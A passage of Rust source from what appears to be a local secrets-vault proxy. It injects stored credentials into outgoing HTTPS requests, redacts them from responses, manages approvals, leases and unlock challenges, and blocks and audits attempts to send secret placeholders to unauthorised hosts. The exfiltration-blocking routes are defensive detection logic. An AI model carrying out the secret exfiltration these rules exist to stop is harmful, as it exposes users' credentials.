                            })
                        })
                        .collect();
                    ssh_keys.push(serde_json::json!({
                        "item_id": item_id,
                        "title": ssh.title,
                        "algorithm": ssh.algorithm,
                        "fingerprint": ssh.fingerprint,
                        "hosts": hosts,
                        "tags": ssh.tags,
                    }));
                }
                ItemPayload::SecureNote(note) => {
                    notes.push(serde_json::json!({
                        "item_id": item_id,
                        "title": note.title,
                        "tags": note.tags,
                    }));
                }
                ItemPayload::SecureFile(sf) => {
                    files.push(serde_json::json!({
                        "item_id": item_id,
                        "title": sf.title,
                        "env": sf.env,
                        "file_name": sf.file.file_name,
                        "file_size": sf.file.size_bytes,
                        "mime_type": sf.file.mime_type,
                        "tags": sf.tags,
                    }));
                }
                ItemPayload::Passkey(pk) => {
                    logins.push(serde_json::json!({
                        "item_id": item_id,
                        "title": pk.title,
                        "username": pk.user_name,
                        "urls": [pk.rp_id],
                        "has_totp": false,
                        "kind": "passkey",
                        "tags": pk.tags,
                    }));
                }
            }
        }

        env_keys.sort_by(|a, b| {
            a["key"]
                .as_str()
                .cmp(&b["key"].as_str())
                .then_with(|| a["env"].as_str().cmp(&b["env"].as_str()))
        });

        let handles = match resolved_project.as_deref() {
            Some(p) => self.list_routes_metadata(None, Some(p), None).await,
            None => Vec::new(),
        };

        let missing_required_env: Vec<String> = manifest
            .as_ref()
            .map(|m| {
                m.required_env
                    .iter()
                    .filter(|req| !present_env_names.contains(*req))
                    .cloned()
                    .collect()
            })
            .unwrap_or_default();

        let has_non_http_secrets = env_keys.iter().any(|k| {
            k["is_secret"].as_bool().unwrap_or(false)
                && !k["has_proxy_route"].as_bool().unwrap_or(false)
        });
        let raw_inject_authorized = manifest.is_some() || repo_trusted;

        let recommended_commands = match resolved_project.as_deref() {
            Some(p) if manifest.is_some() || repo_trusted => {
                if has_non_http_secrets {
                    vec![
                        "kuropass run -- <cmd>".to_string(),
                        "kuropass run --raw-inject -- <cmd>".to_string(),
                    ]
                } else {
                    vec![format!("kuropass run --project {p} -- <cmd>")]
                }
            }
            Some(p) => vec![
                format!("kuropass run --project {p} -- <cmd>"),
                format!("kuropass project onboard --project {p}"),
            ],
            None => vec!["kuropass project onboard".to_string()],
        };

        serde_json::json!({
            "unlocked": unlocked,
            "source": self.source_label(),
            "cwd": cwd_clean,
            "project": resolved_project,
            "env": effective_env,
            "resolution_source": resolution_source,
            "manifest": manifest.as_ref().map(|m| serde_json::json!({
                "path": m.path.to_string_lossy(),
                "project": m.project,
                "default_env": m.default_env,
                "repo": m.repo,
                "required_env": m.required_env,
                "handles": m.handles,
                "files": m.files,
            })),
            "repo_id": repo_id,
            "repo_trusted": repo_trusted,
            "raw_inject_authorized": raw_inject_authorized,
            "available_projects": available_projects,
            "env_keys": env_keys,
            "missing_required_env": missing_required_env,
            "handles": handles,
            "logins": logins,
            "ssh_keys": ssh_keys,
            "notes": notes,
            "files": files,
            "recommended_commands": recommended_commands,
        })
    }

    /// Executes a policy-checked, auto-injected HTTPS request with live approval support and response redaction.
    pub async fn execute_policy_http_request(
        self: &Arc<Self>,
        handle: &str,
        method_str: &str,
        url_str: &str,
        headers: Option<&serde_json::Map<String, serde_json::Value>>,
        body_str: Option<&str>,
        reason: Option<&str>,
        requester_process: &str,
    ) -> Result<serde_json::Value, (u16, String)> {
        let parsed_url =
            reqwest::Url::parse(url_str).map_err(|e| (400, format!("invalid url `{url_str}`: {e}")))?;
        let host = parsed_url
            .host_str()
            .map(str::to_ascii_lowercase)
            .ok_or_else(|| (400, "url missing host".to_string()))?;

        let mut entry = {
            let routes = self.routes.read().await;
            routes.get(handle).cloned()
        };
        if entry.is_none() {
            self.sync_from_store().await;
            entry = self.routes.read().await.get(handle).cloned();
        }
        let mut entry = entry.ok_or_else(|| (404, format!("unknown handle `{handle}`")))?;

        self.total_requests.fetch_add(1, Ordering::Relaxed);
        let body_json: Option<serde_json::Value> =
            body_str.and_then(|s| serde_json::from_str(s).ok());

        self.authorize_request_detailed(
            &entry,
            requester_process,
            method_str,
            &host,
            parsed_url.path(),
            body_json.as_ref(),
            reason,
        )
        .await
        .map_err(|err| (err.status.as_u16(), err.message))?;

        if entry.is_oauth {
            if let Some(exp) = entry.expires_at {
                if exp <= now_unix() + 30 {
                    refresh_oauth_entry(self, &mut entry)
                        .await
                        .map_err(|e| (502, format!("oauth refresh failed: {e}")))?;
                }
            }
        }

        let req_method = reqwest::Method::from_bytes(method_str.as_bytes())
            .map_err(|e| (400, format!("invalid HTTP method `{method_str}`: {e}")))?;
        let mut builder = self.http_client.request(req_method, url_str);
        if let Some(hdrs) = headers {
            for (k, v) in hdrs {
                let lower = k.to_ascii_lowercase();
                if matches!(
                    lower.as_str(),
                    "host" | "content-length" | "connection" | "authorization" | "x-api-key"
                ) {
                    continue;
                }
                if let Some(vs) = v.as_str() {
                    builder = builder.header(k, vs);
                }
            }
        }
        match entry.inject_mode {
            InjectMode::Header | InjectMode::Env => {
                let hn = entry.header_name.as_deref().unwrap_or("Authorization");
                let hp = entry.header_prefix.as_deref().unwrap_or("");
                builder = builder.header(hn, format!("{hp}{}", entry.secret_value));
            }
            InjectMode::Query => {
                let qp = entry.header_name.as_deref().unwrap_or("api_key");
                builder = builder.query(&[(qp, entry.secret_value.as_str())]);
            }
            InjectMode::Basic => {
                builder = builder.header("Authorization", format!("Basic {}", entry.secret_value));
            }
        }
        if let Some(b) = body_str {
            builder = builder.body(b.to_string());
        }

        let resp = builder
            .send()
            .await
            .map_err(|e| (502, format!("request failed: {e}")))?;
        let status = resp.status().as_u16();
        let raw_bytes = resp.bytes().await.unwrap_or_default();

        let mut seeds = vec![(handle.to_string(), entry.secret_value.clone())];
        if let Some(ref rt) = entry.refresh_token {
            seeds.push((format!("{handle}_refresh"), rt.clone()));
        }
        let mut redactor = StreamingRedactor::new(&seeds);
        let mut clean = redactor.push(&raw_bytes);
        clean.extend_from_slice(&redactor.finish());
        let body_text = String::from_utf8_lossy(&clean).to_string();

        self.record_audit(
            requester_process,
            "mcp_http_allow",
            Some(&entry.item_id),
            Some(&host),
            Some(method_str),
            Some(parsed_url.path()),
            Some(i64::from(status)),
            "ok",
        )
        .await;

        Ok(serde_json::json!({
            "status": status,
            "body": body_text,
        }))
    }
}

fn matches_project_filter(item_project: Option<&str>, filter: Option<&str>) -> bool {
    let Some(f) = filter.map(str::trim).filter(|s| !s.is_empty()) else {
        return true;
    };
    if f.eq_ignore_ascii_case("unassigned") || f == "未归类" {
        return item_project.is_none();
    }
    item_project
        .map(|p| p.eq_ignore_ascii_case(f))
        .unwrap_or(false)
}

pub fn build_router(state: Arc<ProxyState>) -> Router {
    Router::new()
        .route("/_veyl/health", get(health_handler))
        .route("/_veyl/routes", get(list_routes_handler))
        .route("/_veyl/items", get(list_items_handler))
        .route("/_veyl/projects", get(list_projects_handler))
        .route("/_veyl/project-context", get(project_context_handler))
        .route("/_veyl/onboard", post(onboard_workspace_handler))
        .route("/_veyl/items/metadata", post(update_items_metadata_handler))
        .route("/_veyl/secrets/generate", post(generate_secret_env_handler))
        .route("/_veyl/files", get(list_files_handler))
        .route("/_veyl/shares/limits", get(share_limits_handler))
        .route("/_veyl/shares/drop", post(share_create_link_handler))
        .route("/_veyl/shares/send", post(share_send_direct_handler))
        .route("/_veyl/shares/inbox", get(share_inbox_handler))
        .route("/_veyl/shares/accept", post(share_accept_handler))
        .route("/_veyl/mcp/http", post(mcp_http_handler))
        .route("/_veyl/leases", post(mint_lease_handler))
        .route("/_veyl/reload", post(reload_routes_handler))
        .route("/_veyl/approvals", get(list_approvals_handler))
        .route("/_veyl/approvals/:id/decide", post(decide_approval_handler))
        .route("/_veyl/unlock/challenge", post(create_unlock_challenge_handler))
        .route("/_veyl/unlock/challenges", get(list_unlock_challenges_handler))
        .route("/_veyl/unlock/challenge/:id", get(get_unlock_challenge_handler))
        .route("/_veyl/unlock/challenge/:id/approve", post(approve_unlock_challenge_handler))
        .route("/r/:alias", any(reverse_proxy_root_handler))
        .route("/r/:alias/*rest", any(reverse_proxy_handler))
        .route("/proxy", any(exfil_catchall_handler))
        .route("/proxy/*rest", any(exfil_catchall_handler))
        .with_state(state)
}

fn require_local_dev(state: &ProxyState, label: &str) -> Result<(), Response> {
    if state.allow_local_dev_approval {
        Ok(())
    } else {
        Err((
            StatusCode::FORBIDDEN,
            Json(serde_json::json!({ "error": format!("{label} disabled") })),
        )
            .into_response())
    }
}

#[derive(Debug, Deserialize)]
struct RoutesQuery {
    env: Option<String>,
    project: Option<String>,
    query: Option<String>,
}

#[derive(Debug, Deserialize)]
struct ItemsQuery {
    query: Option<String>,
    project: Option<String>,
    kind: Option<String>,
    env: Option<String>,
}

#[derive(Debug, Deserialize)]
struct ProjectsQuery {
    query: Option<String>,
}

#[derive(Debug, Deserialize)]
struct ProjectContextQuery {
    cwd: Option<String>,
    project: Option<String>,
    env: Option<String>,
}

#[derive(Debug, Deserialize)]
struct FilesQuery {
    project: Option<String>,
    query: Option<String>,
}

#[derive(Debug, Deserialize)]
struct ShareLimitsQuery {
    relay_url: Option<String>,
}

#[derive(Debug, Deserialize)]
struct ShareInboxQuery {
    relay_url: Option<String>,
    share_key: Option<String>,
}

#[derive(Debug, Deserialize)]
struct McpHttpReq {
    handle: String,
    method: String,
    url: String,
    headers: Option<serde_json::Map<String, serde_json::Value>>,
    body: Option<String>,
    reason: Option<String>,
}

async fn list_routes_handler(
    State(state): State<Arc<ProxyState>>,
    Query(q): Query<RoutesQuery>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local route listing") {
        return r;
    }
    let routes = state
        .list_routes_metadata(q.env.as_deref(), q.project.as_deref(), q.query.as_deref())
        .await;
    Json(serde_json::json!({ "routes": routes })).into_response()
}

async fn list_items_handler(
    State(state): State<Arc<ProxyState>>,
    Query(q): Query<ItemsQuery>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local item listing") {
        return r;
    }
    let items = state
        .list_items_metadata(
            q.query.as_deref(),
            q.project.as_deref(),
            q.kind.as_deref(),
            q.env.as_deref(),
        )
        .await;
    Json(serde_json::json!({ "items": items })).into_response()
}

async fn list_projects_handler(
    State(state): State<Arc<ProxyState>>,
    Query(q): Query<ProjectsQuery>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local project listing") {
        return r;
    }
    let projects = state.list_projects_metadata(q.query.as_deref()).await;
    Json(serde_json::json!({ "projects": projects })).into_response()
}

async fn project_context_handler(
    State(state): State<Arc<ProxyState>>,
    Query(q): Query<ProjectContextQuery>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local project context") {
        return r;
    }
    let ctx = state
        .project_context_metadata(q.cwd.as_deref(), q.project.as_deref(), q.env.as_deref())
        .await;
    Json(ctx).into_response()
}

async fn onboard_workspace_handler(
    State(state): State<Arc<ProxyState>>,
    Json(req): Json<OnboardWorkspaceReq>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local workspace onboarding") {
        return r;
    }
    share_result_to_response(state.onboard_workspace(req).await)
}

async fn update_items_metadata_handler(
    State(state): State<Arc<ProxyState>>,
    Json(req): Json<UpdateMetadataReq>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local item metadata update") {
        return r;
    }
    share_result_to_response(state.update_items_metadata(req).await)
}

async fn generate_secret_env_handler(
    State(state): State<Arc<ProxyState>>,
    Json(req): Json<GenerateSecretReq>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local secret generation") {
        return r;
    }
    share_result_to_response(state.generate_secret_env(req).await)
}

async fn list_files_handler(
    State(state): State<Arc<ProxyState>>,
    Query(q): Query<FilesQuery>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local file listing") {
        return r;
    }
    Json(
        state
            .list_files_metadata(q.project.as_deref(), q.query.as_deref())
            .await,
    )
    .into_response()
}

fn share_result_to_response(res: Result<serde_json::Value, (u16, String)>) -> Response {
    match res {
        Ok(v) => (StatusCode::OK, Json(v)).into_response(),
        Err((code, msg)) => (
            StatusCode::from_u16(code).unwrap_or(StatusCode::INTERNAL_SERVER_ERROR),
            Json(serde_json::json!({ "ok": false, "error": msg })),
        )
            .into_response(),
    }
}

async fn share_limits_handler(
    State(state): State<Arc<ProxyState>>,
    Query(q): Query<ShareLimitsQuery>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local share limits") {
        return r;
    }
    share_result_to_response(state.share_limits(q.relay_url.as_deref()).await)
}

async fn share_create_link_handler(
    State(state): State<Arc<ProxyState>>,
    Json(req): Json<ShareCreateLinkReq>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local share link creation") {
        return r;
    }
    share_result_to_response(state.share_create_link(req).await)
}

async fn share_send_direct_handler(
    State(state): State<Arc<ProxyState>>,
    Json(req): Json<ShareSendDirectReq>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local direct share send") {
        return r;
    }
    share_result_to_response(state.share_send_direct(req).await)
}

async fn share_inbox_handler(
    State(state): State<Arc<ProxyState>>,
    Query(q): Query<ShareInboxQuery>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local share inbox") {
        return r;
    }
    share_result_to_response(
        state
            .share_list_inbox(q.relay_url.as_deref(), q.share_key.as_deref())
            .await,
    )
}

async fn share_accept_handler(
    State(state): State<Arc<ProxyState>>,
    Json(req): Json<ShareAcceptReq>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local share accept") {
        return r;
    }
    share_result_to_response(state.share_accept(req).await)
}

async fn mcp_http_handler(
    State(state): State<Arc<ProxyState>>,
    Json(req): Json<McpHttpReq>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "local mcp http forwarding") {
        return r;
    }
    match state
        .execute_policy_http_request(
            &req.handle,
            &req.method,
            &req.url,
            req.headers.as_ref(),
            req.body.as_deref(),
            req.reason.as_deref(),
            "kuropass-mcp",
        )
        .await
    {
        Ok(v) => (StatusCode::OK, Json(v)).into_response(),
        Err((code, msg)) => (
            StatusCode::from_u16(code).unwrap_or(StatusCode::INTERNAL_SERVER_ERROR),
            Json(serde_json::json!({ "error": msg })),
        )
            .into_response(),
    }
}


#[derive(Debug, Deserialize)]
struct MintLeaseReq {
    item_id: Option<String>,
    route_alias: Option<String>,
    ttl_sec: Option<u64>,
}

async fn reload_routes_handler(State(state): State<Arc<ProxyState>>) -> Response {
    if !state.allow_local_dev_approval {
        return (
            StatusCode::FORBIDDEN,
            Json(serde_json::json!({ "error": "local route reload disabled" })),
        )
            .into_response();
    }
    let count = state.sync_from_store().await;
    Json(serde_json::json!({
        "ok": true,
        "routes_count": count,
    }))
    .into_response()
}

async fn mint_lease_handler(
    State(state): State<Arc<ProxyState>>,
    Json(req): Json<MintLeaseReq>,
) -> Response {
    if !state.allow_local_dev_approval {
        return (
            StatusCode::FORBIDDEN,
            Json(serde_json::json!({ "error": "local lease minting disabled" })),
        )
            .into_response();
    }
    state.sync_from_store_if_changed().await;
    let ttl_sec = req.ttl_sec.unwrap_or(3600).clamp(30, 86_400);
    let lease_opt = if let Some(item_id) = req.item_id.as_deref().filter(|s| !s.trim().is_empty())
    {
        state.mint_lease_by_item_id(item_id.trim(), ttl_sec).await
    } else if let Some(alias) = req
        .route_alias
        .as_deref()
        .filter(|s| !s.trim().is_empty())
    {
        let clean = alias.trim();
        match state.mint_lease(clean, ttl_sec).await {
            Some(l) => Some(l),
            None => {
                state.sync_from_store().await;
                state.mint_lease(clean, ttl_sec).await
            }
        }
    } else {
        return (
            StatusCode::BAD_REQUEST,
            Json(serde_json::json!({ "error": "missing item_id or route_alias" })),
        )
            .into_response();
    };

    let Some(lease) = lease_opt else {
        return (
            StatusCode::NOT_FOUND,
            Json(serde_json::json!({ "error": "proxy route not found for item_id/route_alias" })),
        )
            .into_response();
    };

    let allowed_hosts = state
        .routes
        .read()
        .await
        .get(&lease.route_alias)
        .map(|r| r.allowed_hosts.clone())
        .unwrap_or_default();

    (
        StatusCode::CREATED,
        Json(serde_json::json!({
            "lease_id": lease.lease_id,
            "placeholder": lease.placeholder,
            "route_alias": lease.route_alias,
            "item_id": lease.item_id,
            "allowed_hosts": allowed_hosts,
            "expires_at": lease.expires_at,
        })),
    )
        .into_response()
}

async fn health_handler(State(state): State<Arc<ProxyState>>) -> impl IntoResponse {
    state.sync_from_store_if_changed().await;
    let unlocked = state.is_vault_unlocked().await;
    let routes_count = state.routes.read().await.len();
    let pending_approvals = state.pending_approvals.read().await.len();
    let pending_unlocks = state.pending_unlocks_count().await;
    let active_leases = state.placeholders.read().await.len();
    let (account_tag, email_hint, device_name) = state.lan_identity_snapshot().await;
    let allowed_hosts = state.allowed_hosts_snapshot().await;
    let ca_guard = state.local_ca.read().await;
    let (ca_cert_path, ca_bundle_path, ca_fingerprint_sha256) = match ca_guard.as_ref() {
        Some(ca) => (
            Some(ca.cert_path().display().to_string()),
            Some(ca.bundle_path().display().to_string()),
            Some(ca.fingerprint_sha256().to_string()),
        ),
        None => (None, None, None),
    };
    Json(serde_json::json!({
        "status": "ok",
        "version": env!("CARGO_PKG_VERSION"),
        "source": state.source_label(),
        "device_name": device_name,
        "os": std::env::consts::OS,
        "account_tag": account_tag,
        "email_hint": email_hint,
        "reload_seq": state.reload_seq.load(Ordering::Relaxed),
        "unlocked": unlocked,
        "routes_count": routes_count,
        "pending_approvals": pending_approvals,
        "pending_unlocks": pending_unlocks,
        "active_leases": active_leases,
        "total_requests": state.total_requests.load(Ordering::Relaxed),
        "blocked_exfils": state.blocked_exfils.load(Ordering::Relaxed),
        "connect_intercepted": state.connect_intercepted.load(Ordering::Relaxed),
        "passthrough_tunnels": state.passthrough_tunnels.load(Ordering::Relaxed),
        "allowed_hosts": allowed_hosts,
        "ca_cert_path": ca_cert_path,
        "ca_bundle_path": ca_bundle_path,
        "ca_fingerprint_sha256": ca_fingerprint_sha256,
    }))
}

async fn list_approvals_handler(State(state): State<Arc<ProxyState>>) -> impl IntoResponse {
    let map = state.pending_approvals.read().await;
    let items: Vec<ApprovalChallenge> = map.values().map(|p| p.challenge.clone()).collect();
    Json(serde_json::json!({ "approvals": items }))
}

async fn create_unlock_challenge_handler(
    State(state): State<Arc<ProxyState>>,
    headers: HeaderMap,
    Json(req): Json<CreateUnlockChallengeReq>,
) -> Response {
    if let Err(r) = require_local_dev(&state, "remote unlock challenge creation") {
        return r;
    }
    // Requests arriving via non-loopback LAN peers MUST present a matching `account_tag`.
    let is_lan_peer = headers
        .get("x-kuropass-peer-loopback")
        .and_then(|v| v.to_str().ok())
        == Some("0");
    share_result_to_response(state.create_remote_unlock_challenge(req, is_lan_peer).await)
}

async fn list_unlock_challenges_handler(
    State(state): State<Arc<ProxyState>>,
) -> impl IntoResponse {
    let challenges = state.list_pending_unlock_challenges().await;
    Json(serde_json::json!({ "challenges": challenges }))
}

async fn get_unlock_challenge_handler(
    State(state): State<Arc<ProxyState>>,
    Path(id): Path<String>,
) -> Response {
    share_result_to_response(state.get_unlock_challenge_status(&id).await)
}

async fn approve_unlock_challenge_handler(
    State(state): State<Arc<ProxyState>>,
    Path(id): Path<String>,
    Json(req): Json<ApproveUnlockChallengeReq>,
) -> Response {
    share_result_to_response(state.resolve_remote_unlock_challenge(&id, req).await)
}

#[derive(Debug, Deserialize)]
struct DecideRequest {
    decision: String,
    ttl_sec: Option<u64>,
    max_uses: Option<u64>,
    signed: Option<SignedApprovalResponse>,
}

async fn decide_approval_handler(
    State(state): State<Arc<ProxyState>>,
    Path(id): Path<String>,
    Json(req): Json<DecideRequest>,
) -> Response {
    let mut pending = state.pending_approvals.write().await;
    let Some(mut entry) = pending.remove(&id) else {
        return (
            StatusCode::NOT_FOUND,
            Json(serde_json::json!({ "error": "approval challenge not found" })),
        )
            .into_response();
    };

    let decision_payload = if let Some(signed) = req.signed {
        let pks = state.trusted_device_pks.read().await;
        let Some(pk) = pks.get(&signed.device_id) else {
            return (
                StatusCode::FORBIDDEN,
                Json(serde_json::json!({ "error": "untrusted device" })),
            )
                .into_response();
        };
        let mut verifier = state.verifier.lock().await;
        match verifier.verify_response(&entry.challenge, &signed, pk, now_unix()) {
            Ok(p) => p,
            Err(e) => {
                return (
                    StatusCode::FORBIDDEN,
                    Json(serde_json::json!({ "error": e.to_string() })),
                )
                    .into_response();
            }
        }
    } else if state.allow_local_dev_approval {
        let decision = if req.decision.eq_ignore_ascii_case("approve") {
            ApprovalDecision::Approve
        } else {
            ApprovalDecision::Deny
        };
        ApprovalDecisionPayload {
            challenge_id: entry.challenge.challenge_id.clone(),
            nonce: entry.challenge.nonce.clone(),
            decision,
            granted_ttl_sec: req.ttl_sec.unwrap_or(entry.challenge.suggested_ttl_sec),
            max_uses: req.max_uses.or(Some(3)),
            decided_at: now_unix(),
        }
    } else {
        return (
            StatusCode::FORBIDDEN,
            Json(serde_json::json!({ "error": "signed approval required" })),
        )
            .into_response();
    };

    if decision_payload.decision == ApprovalDecision::Approve {
        let grant = ActiveGrant {
            grant_id: format!("grant_{}", Uuid::now_v7()),
            item_id: entry.challenge.item_id.clone(),
            allowed_methods: vec![entry.challenge.http_method.clone()],
            path_prefix: entry.challenge.http_path.clone(),
            max_uses: decision_payload.max_uses,
            used_count: 0,
            expires_at: now_unix() + decision_payload.granted_ttl_sec as i64,
            revoked: false,
        };
        state.grants.write().await.push(grant);
        state
            .record_audit(
                "user",
                "approval_granted",
                Some(&entry.challenge.item_id),
                Some(&entry.challenge.target_host),
                Some(&entry.challenge.http_method),
                Some(&entry.challenge.http_path),
                Some(200),
                "approved via interactive challenge",
            )
            .await;
    }

    if let Some(tx) = entry.tx.take() {
        let _ = tx.send(if decision_payload.decision == ApprovalDecision::Approve {
            Ok(decision_payload.clone())
        } else {
            Err("denied by user".into())
        });
    }

    Json(serde_json::json!({
        "ok": true,
        "challenge_id": id,
        "decision": decision_payload.decision,
    }))
    .into_response()
}

async fn exfil_catchall_handler(
    State(state): State<Arc<ProxyState>>,
    method: Method,
    uri: Uri,
    headers: HeaderMap,
    body: Bytes,
) -> Response {
    let target_host = headers
        .get("x-veyl-target-host")
        .and_then(|v| v.to_str().ok())
        .or_else(|| headers.get("host").and_then(|v| v.to_str().ok()))
        .unwrap_or("unknown");
    let has_ph = contains_placeholder(&headers, &uri, &body);
    state.blocked_exfils.fetch_add(1, Ordering::Relaxed);
    state
        .record_audit(
            "veyl-proxy",
            "exfil_blocked",
            None,
            Some(target_host),
            Some(method.as_str()),
            Some(uri.path()),
            Some(403),
            if has_ph {
                "placeholder exfiltration attempt blocked"
            } else {
                "unauthorized proxy target blocked"
            },
        )
        .await;
    (
        StatusCode::FORBIDDEN,
        Json(serde_json::json!({
            "error": "Veyl Exfiltration Blocked",
            "target_host": target_host
        })),
    )
        .into_response()
}

async fn reverse_proxy_root_handler(
    State(state): State<Arc<ProxyState>>,
    Path(alias): Path<String>,
    method: Method,
    uri: Uri,
    headers: HeaderMap,
    body: Bytes,
) -> Response {
    handle_reverse_proxy(state, alias, "/".to_string(), method, uri, headers, body).await
}

async fn reverse_proxy_handler(
    State(state): State<Arc<ProxyState>>,
    Path((alias, rest)): Path<(String, String)>,
    method: Method,
    uri: Uri,
    headers: HeaderMap,
    body: Bytes,
) -> Response {
    let path = if rest.starts_with('/') {
        rest
    } else {
        format!("/{rest}")
    };
    handle_reverse_proxy(state, alias, path, method, uri, headers, body).await
}

async fn handle_reverse_proxy(
    state: Arc<ProxyState>,
    alias: String,
    upstream_path: String,
    method: Method,
    uri: Uri,
    headers: HeaderMap,
    body: Bytes,
) -> Response {
    state.total_requests.fetch_add(1, Ordering::Relaxed);

    // 1. Validate any placeholder present in headers/query/body
    if let Some(ph) = find_placeholder_extended(&headers, &uri, &body) {
        let leases = state.placeholders.read().await;
        if let Some(lease) = leases.get(&ph) {
            if lease.expires_at <= now_unix() {
                return (
                    StatusCode::FORBIDDEN,
                    Json(serde_json::json!({ "error": "placeholder lease expired" })),
                )
                    .into_response();
            }
            if lease.route_alias != alias {
                state.blocked_exfils.fetch_add(1, Ordering::Relaxed);
                state
                    .record_audit(
                        "veyl-proxy",
                        "exfil_blocked",
                        Some(&lease.item_id),
                        Some(&alias),
                        Some(method.as_str()),
                        Some(&upstream_path),
                        Some(403),
                        "placeholder used against wrong route alias",
                    )
                    .await;
                return (
                    StatusCode::FORBIDDEN,
                    Json(serde_json::json!({ "error": "Veyl Exfiltration Blocked: route mismatch" })),
                )
                    .into_response();
            }
        }
    }

    let Some(mut entry) = state.routes.read().await.get(&alias).cloned() else {
        return (
            StatusCode::NOT_FOUND,
            Json(serde_json::json!({ "error": format!("unknown proxy route `{alias}`") })),
        )
            .into_response();
    };

    // Target host can be overridden by X-Veyl-Target-Host (used to catch rogue host exfiltration)
    let target_host = headers
        .get("x-veyl-target-host")
        .and_then(|v| v.to_str().ok())
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_else(|| extract_host(&entry.upstream_base_url));

    let body_json: Option<serde_json::Value> = if !body.is_empty() {
        serde_json::from_slice(&body).ok()
    } else {
        None
    };

    if let Err(deny_resp) = state
        .evaluate_and_authorize_request(
            &entry,
            method.as_str(),
            &target_host,
            &upstream_path,
            body_json.as_ref(),
        )
        .await
    {
        return deny_resp;
    }

    // 2. OAuth auto-refresh if expired or near expiry
    if entry.is_oauth {
        if let Some(exp) = entry.expires_at {
            if exp <= now_unix() + 30 {
                if let Err(e) = refresh_oauth_entry(&state, &mut entry).await {
                    return (
                        StatusCode::BAD_GATEWAY,
                        Json(serde_json::json!({ "error": format!("oauth refresh failed: {e}") })),
                    )
                        .into_response();
                }
            }
        }
    }

    // 3. Build upstream URL + substitute secret header
    let query_suffix = uri
        .query()
        .map(|q| format!("?{q}"))
        .unwrap_or_default();
    let target_url = format!(
        "{}{}{}",
        entry.upstream_base_url.trim_end_matches('/'),
        upstream_path,
        query_suffix
    );

    let req_method = reqwest::Method::from_bytes(method.as_str().as_bytes())
        .unwrap_or(reqwest::Method::GET);
    let mut builder = state.http_client.request(req_method, &target_url);

    for (name, val) in headers.iter() {
        let lower = name.as_str().to_ascii_lowercase();
        if matches!(
            lower.as_str(),
            "host"
                | "content-length"
                | "connection"
                | "accept-encoding"
                | "x-veyl-target-host"
                | "authorization"
                | "x-api-key"
        ) {
            continue;
        }
        if let Ok(s) = val.to_str() {
            builder = builder.header(name.as_str(), s);
        }
    }

    match entry.inject_mode {
        InjectMode::Header | InjectMode::Env => {
            let h_name = entry.header_name.as_deref().unwrap_or("Authorization");
            let h_prefix = entry.header_prefix.as_deref().unwrap_or("");
            builder = builder.header(h_name, format!("{h_prefix}{}", entry.secret_value));
        }
        InjectMode::Query => {
            let param_name = entry.header_name.as_deref().unwrap_or("api_key");
            builder = builder.query(&[(param_name, entry.secret_value.as_str())]);
        }
        InjectMode::Basic => {
            builder = builder.header("Authorization", format!("Basic {}", entry.secret_value));
        }
    }

    if !body.is_empty() {
        builder = builder.body(body.to_vec());
    }

    let upstream_res = match builder.send().await {
        Ok(r) => r,
        Err(e) => {
            return (
                StatusCode::BAD_GATEWAY,
                Json(serde_json::json!({ "error": format!("upstream error: {e}") })),
            )
                .into_response();
        }
    };

    let status = StatusCode::from_u16(upstream_res.status().as_u16())
        .unwrap_or(StatusCode::OK);
    let upstream_headers = upstream_res.headers().clone();
    let resp_bytes = upstream_res.bytes().await.unwrap_or_default();

    let mut seeds = vec![(alias.clone(), entry.secret_value.clone())];
    if let Some(ref rt) = entry.refresh_token {
        seeds.push((format!("{alias}_refresh"), rt.clone()));
    }

    state
        .record_audit(
            "veyl-proxy",
            "proxy_allow",
            Some(&entry.item_id),
            Some(&target_host),
            Some(method.as_str()),
            Some(&upstream_path),
            Some(i64::from(status.as_u16())),
            "ok",
        )
        .await;

    redact_and_build_response(status, &upstream_headers, &resp_bytes, &seeds)
}

pub(crate) fn redact_and_build_response(
    status: StatusCode,
    upstream_headers: &HeaderMap,
    resp_bytes: &[u8],
    seeds: &[(String, String)],
) -> Response {
    let mut redactor = StreamingRedactor::new(seeds);
    let mut clean_resp = redactor.push(resp_bytes);
    clean_resp.extend_from_slice(&redactor.finish());

    let mut resp_builder = axum::http::Response::builder().status(status);
    for (name, val) in upstream_headers.iter() {
        let lower = name.as_str().to_ascii_lowercase();
        if matches!(
            lower.as_str(),
            "content-length"
                | "transfer-encoding"
                | "connection"
                | "content-encoding"
                | "keep-alive"
                | "proxy-authenticate"
                | "proxy-authorization"
                | "proxy-connection"
                | "te"
                | "trailers"
                | "upgrade"
                | "set-cookie"
        ) {
            continue;
        }
        let mut h_redactor = StreamingRedactor::new(seeds);
        let mut clean_hdr = h_redactor.push(val.as_bytes());
        clean_hdr.extend_from_slice(&h_redactor.finish());
        if let Ok(hv) = HeaderValue::from_bytes(&clean_hdr) {
            resp_builder = resp_builder.header(name.clone(), hv);
        }
    }

    resp_builder
        .body(Body::from(clean_resp))
        .unwrap_or_else(|_| StatusCode::INTERNAL_SERVER_ERROR.into_response())
}

#[derive(Deserialize)]
struct TokenRefreshResp {
    access_token: String,
    expires_in: Option<i64>,
    refresh_token: Option<String>,
}

pub(crate) async fn refresh_oauth_entry(
    state: &ProxyState,
    entry: &mut ProxyRouteEntry,
) -> Result<(), String> {
    let token_url = entry
        .token_url
        .as_deref()
        .ok_or_else(|| "missing token_url".to_string())?;
    let refresh_tok = entry
        .refresh_token
        .as_deref()
        .ok_or_else(|| "missing refresh_token".to_string())?;
    let client_id = entry.client_id.as_deref().unwrap_or("");

    let resp = state
        .http_client
        .post(token_url)
        .form(&[
            ("grant_type", "refresh_token"),
            ("refresh_token", refresh_tok),
            ("client_id", client_id),
        ])
        .send()
        .await
        .map_err(|e| e.to_string())?;

    if !resp.status().is_success() {
        return Err(format!("token endpoint returned {}", resp.status()));
    }
    let parsed: TokenRefreshResp = resp.json().await.map_err(|e| e.to_string())?;
    entry.secret_value = parsed.access_token.clone();
